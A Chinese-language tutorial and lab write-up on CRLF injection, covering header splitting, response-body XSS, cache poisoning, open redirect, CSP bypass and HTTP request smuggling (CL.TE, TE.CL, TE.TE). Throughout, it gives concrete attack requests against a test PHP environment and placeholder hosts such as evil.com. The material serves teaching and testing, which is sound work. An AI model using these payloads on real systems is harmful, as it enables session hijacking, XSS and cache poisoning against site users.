# **什么是CRLF**

- **CR**：Carriage Return，回车符，ASCII码为 `13`，URL编码为 `%0d`。
- **LF**：Line Feed，换行符，ASCII码为 `10`，URL编码为 `%0a`。

在`HTTP`协议中，**CRLF（%0d%0a）用于分隔HTTP`头`和`正文`，也用于分隔不同的HTTP头**。

> 这是一个HTTP响应的基本结构：

```http
HTTP/1.1 200 OK[CR][LF]
Header1: Value1[CR][LF]
Header2: Value2[CR][LF]
[CR][LF]
（这里是响应正文）
```

**关键点**：谁能控制`[CR][LF]`，谁就能控制HTTP消息的结构。

---

# **HTTP响应头拆分/注入**

> 这是最常见的CRLF注入形式。当应用程序将未经处理或转义的用户输入，直接插入到HTTP响应头中时，攻击者就可以通过注入CRLF序列来注入任意HTTP头或提前结束响应头，开始编写响应体。

## · 攻击原理

假设有一个功能，会根据用户输入的`username`参数来设置一个欢迎头。

**正常请求**：
`GET /welcome?username=Alice HTTP/1.1`

**正常响应**：

```http
HTTP/1.1 200 OK
...
X-Welcome-Message: Hello, Alice
（页面正文）
```

**攻击请求**：
攻击者构造一个恶意的`username`值：`Alice%0d%0aSet-Cookie: sessionid=evil_cookie`

- `%0d%0a` 就是CRLF。
- `Set-Cookie: sessionid=evil_cookie` 是攻击者想注入的头部。

**恶意响应**：

```http
HTTP/1.1 200 OK
...
X-Welcome-Message: Hello, Alice
Set-Cookie: sessionid=evil_cookie
（页面正文）
```

> 攻击者成功地注入了一个`Set-Cookie`头，`这可以用于会话固定攻击`

## · 响应体注入

> 攻击者不仅可以注入头部，还可以通过注入两个连续的CRLF来提前结束头部区块，然后开始编写响应体。

**攻击请求**：
`GET /welcome?username=Alice%0d%0a%0d%0a<script>alert('XSS')</script> HTTP/1.1`

**恶意响应**：

```http
HTTP/1.1 200 OK
...
X-Welcome-Message: Hello, Alice [CR][LF] -> 结束响应头
[CR][LF] -> 响应空行
<script>alert('XSS')</script>
```

注意第一个`%0d%0a`结束了`X-Welcome-Message`头，第二个`%0d%0a`创建了一个空行，标志着HTTP头的结束。之后的所有内容都会被浏览器视为响应体。这导致了反射型XSS，但它是由HTTP头注入触发的，通常可以绕过一些基于HTML的内容过滤器。

---

# **HTTP请求头注入**

> 这种攻击发生在将用户输入拼接到**HTTP请求**中时，常见于服务器端向其他后端服务发起的请求（如反向代理、Web服务调用等）。

## · 攻击场景

`通过Host头或X-Forwarded-Host头注入`

> 假设一个应用使用`Host`头来生成重定向URL或构建绝对链接。

**正常请求**：

```http
GET / HTTP/1.1
Host: www.example.com
```

**正常响应**（页面中包含一个资源链接）：
`<link rel="canonical" href="https://www.example.com/page.html" />`

**攻击请求**：
攻击者发送一个畸形的`Host`头：

```http
GET / HTTP/1.1
Host: www.example.com%0d%0aX-Forwarded-Host: evil.com
```

如果应用程序没有正确验证和清理`Host`头，它可能会将整个字符串用于生成URL。

**恶意响应**：

```http
HTTP/1.1 200 OK
...
<link rel="canonical" href="https://www.example.com
X-Forwarded-Host: evil.com/page.html" />
```

> 这通常会导致链接损坏，但如果应用程序逻辑是将这个值直接插入到某个HTTP响应头中，就可能演变为响应头注入。

一个更经典的例子是与反向代理结合。如果应用程序信任`X-Forwarded-Host`头，并直接将其用于`Location`重定向头：

**攻击请求**：

```http
GET /login HTTP/1.1
Host: www.example.com
X-Forwarded-Host: evil-phishing.com
```

**恶意响应**：

```http
HTTP/1.1 302 Found
Location: https://evil-phishing.com/dashboard
```

> 这会导致用户被重定向到攻击者控制的钓鱼网站。

## · 实际攻击影响与利用场景

**会话固定**： 通过注入`Set-Cookie`头，为受害者设置一个已知的会话ID。

**跨站脚本（XSS）**： 如上所述，通过注入响应体直接执行JavaScript。

**Web缓存投毒**： 注入影响缓存行为的头（如`X-Cache`）或投毒缓存键，使得后续用户收到被篡改的缓存内容。

**安全功能绕过**： 注入`X-XSS-Protection: 0`或`Content-Security-Policy`头来禁用浏览器的安全机制。

**开放重定向**： 通过注入`Location`头，将用户引导至恶意网站。

**HTTP请求走私**： 在某些复杂的网络架构中，CRLF注入可能被用于触发请求走私攻击。

---

# **可能出现CRLF注入的页面**

## · 重定向/跳转功能

```http
GET /redirect?url=https://target.com%0D%0ASet-Cookie:sessionid=malicious HTTP/1.1
```

- `?redirect=`
- `?return=`
- `?next=`
- `?url=`
- `?target=`

## · 搜索功能

```http
GET /search?q=test%0D%0AX-Forwarded-Host:evil.com HTTP/1.1
```

- 搜索结果显示在页面标题或HTTP头中时

## · 用户输入显示在头部的功能

- 文件下载功能（文件名在Content-Disposition中）
- 错误消息显示在头部
- 语言选择功能

## · 登录/注册页面

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=test%0D%0AAdmin:true&password=test
```

## · HTTP头参数

- `X-Forwarded-Host`
- `User-Agent`
- `Referer`
- 任何客户端可控的HTTP头

---

# **漏洞复现**

> 简单搭建了一个php漏洞环境

![1762950467223](images/1762950467223.png)

![1762950479395](images/1762950479395.png)

![1762955513823](images/1762955513823.png)

## · 会话固定攻击

> 抓包观察cookie，现在的cookie是hacker

`注入payload`

```http
hacker%0d%0aSet-Cookie:malicious=alice&method=raw
```

![1762952972843](images/1762952972843.png)

## · XSS via 响应体注入

```http
inject=data%0d%0a%0d%0a<script>alert(1)</script>&method=raw
```

![1762953250505](images/1762953250505.png)

![1762953337569](images/1762953337569.png)

## · Web缓存投毒

> 注入影响缓存行为的HTTP头，毒化CDN或反向代理缓存。
>
> 后续访问相同缓存键的用户会收到被投毒的响应。

### 1. 缓存键投毒

```http
GET /crlf-test/cache.php?page=home HTTP/1.1
Host: normal.com%0d%0aX-Cache-Key: poisoned-key
User-Agent: Mozilla/5.0...
```

![1762954413341](images/1762954413341.png)

> **缓存隔离绕过**：不同Host的请求可能共享同一个缓存条目
>
> **缓存污染**：攻击者的响应被错误地缓存并服务于其他用户
>
> **缓存混淆**：后续合法用户可能收到攻击者准备的恶意内容
>
> ```bash
> 正常请求：Host: example.com → 缓存键：example.com/home
> 攻击请求：Host: example.com + 注入X-Cache-Key → 缓存键：poisoned-key
> 后续请求：Host: example.com 可能收到攻击者的缓存内容
> ```

### 2. 缓存控制投毒

```http
GET /crlf-test/cache.php?page=home HTTP/1.1
Host: 127.0.0.1%0d%0aX-Cache-Info:%20HIT%0d%0aCache-Control:%20public,%20max-age=3600
```

![1762954209298](images/1762954209298.png)

> **强制缓存**：`public, max-age=3600` 强制缓存1小时
>
> **伪造缓存状态**：`X-Cache-Info: HIT` 让用户误以为内容来自合法缓存
>
> **延长攻击时效**：恶意内容在缓存中保留更长时间
>
> ```bash
> 即使修复了漏洞，被投毒的缓存内容仍会服务给用户
> 攻击者可以预置恶意内容在缓存中
> 影响范围扩大到所有使用同一缓存系统的用户
> ```

### 3. Vary头投毒

```http
GET /crlf-test/cache.php?page=home HTTP/1.1
Host: 127.0.0.1%0d%0aVary:%20User-Agent,%20X-Injected
```

![1762954487323](images/1762954487323.png)

> **缓存碎片化**：为每个`X-Injected`头值创建独立的缓存条目
>
> **DoS攻击**：通过创建大量缓存变体来消耗缓存服务器资源
>
> **精准投毒**：针对特定用户群体投毒
>
> ```bash
> 攻击请求：Vary: User-Agent, X-Injected: evil
> 缓存系统：为 User-Agent + X-Injected: evil 创建独立缓存
> 后续攻击：诱导用户发送包含 X-Injected: evil 的请求
> 结果：用户收到攻击者准备的恶意缓存内容
> ```

### 4. 缓存投毒+XSS组合攻击

```http
GET /crlf-test/cache_test.php?page=home HTTP/1.1
Host: example.com%0d%0aCache-Control:%20public,%20max-age=3600%0d%0a%0d%0a<script>alert('Cached%20XSS')</script>
```

### 5. 会话固定 + 缓存投毒

```http
GET /crlf-test/cache_test.php?page=dashboard HTTP/1.1
Host: example.com%0d%0aSet-Cookie:%20sessionid=attacker_controlled%0d%0aCache-Control:%20public,%20max-age=300
```

## · 安全功能绕过

```http
http://10.0.0.222/crlf-test/vulnerable.php?user=test%0d%0aContent-Security-Policy:%20default-src%20*
```

> 发送请求观察注入的CSP头
>
> 验证浏览器是否应用了注入的策略

## · 开放重定向

```http
http://10.0.0.222/crlf-test/vulnerable.php?redirect=http://evil.com%0d%0aX-Injected:%20true
```

![1762955018242](images/1762955018242.png)

![1762955113245](images/1762955113245.png)

## · HTTP请求走私

> 前端和后端服务器对HTTP请求结束位置的判断不一致

```http
target_url=/api/data%0d%0aContent-Length:%200%0d%0a%0d%0aGET%20/admin%20HTTP/1.1%0d%0aHost:%20backend-service.com
```

### 1. CL.TE 攻击

> （前端用Content-Length，后端用Transfer-Encoding）

**攻击原理**：

- 前端服务器信任 `Content-Length` 头
- 后端服务器信任 `Transfer-Encoding` 头

**解析过程**：

- **前端**：看到 `Content-Length: 6`，认为请求体是 `0\r\n\r\nG`
- **后端**：看到 `Transfer-Encoding: chunked`，按分块编码解析：
  - 第一个块：`0`（长度为0的块，结束）
  - 剩余的 `G` 被当作**下一个请求**的开始

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

### 2. TE.CL攻击

> （前端用Transfer-Encoding，后端用Content-Length）

**攻击原理**：

- 前端服务器信任 `Transfer-Encoding` 头
- 后端服务器信任 `Content-Length` 头

**解析过程**：

- **前端**：按分块编码解析，看到 `12`（18字节的块），然后 `0`（结束块）
- **后端**：看到 `Content-Length: 4`，只读取前4个字节 `12\r\n`，剩余的 `GPOST /admin HTTP/1.1\r\n0\r\n\r\n` 被当作下一个请求

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 4
Transfer-Encoding: chunked

12
GPOST /admin HTTP/1.1
0
```

### 3. TE.TE 攻击

**攻击原理**：

- 前后端都声称支持 `Transfer-Encoding`
- 但对畸形的 `Transfer-Encoding` 头处理不同

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: xchunked

5c
GPOST /admin HTTP/1.1\r\nHost: example.com\r\n\r\n
0
```

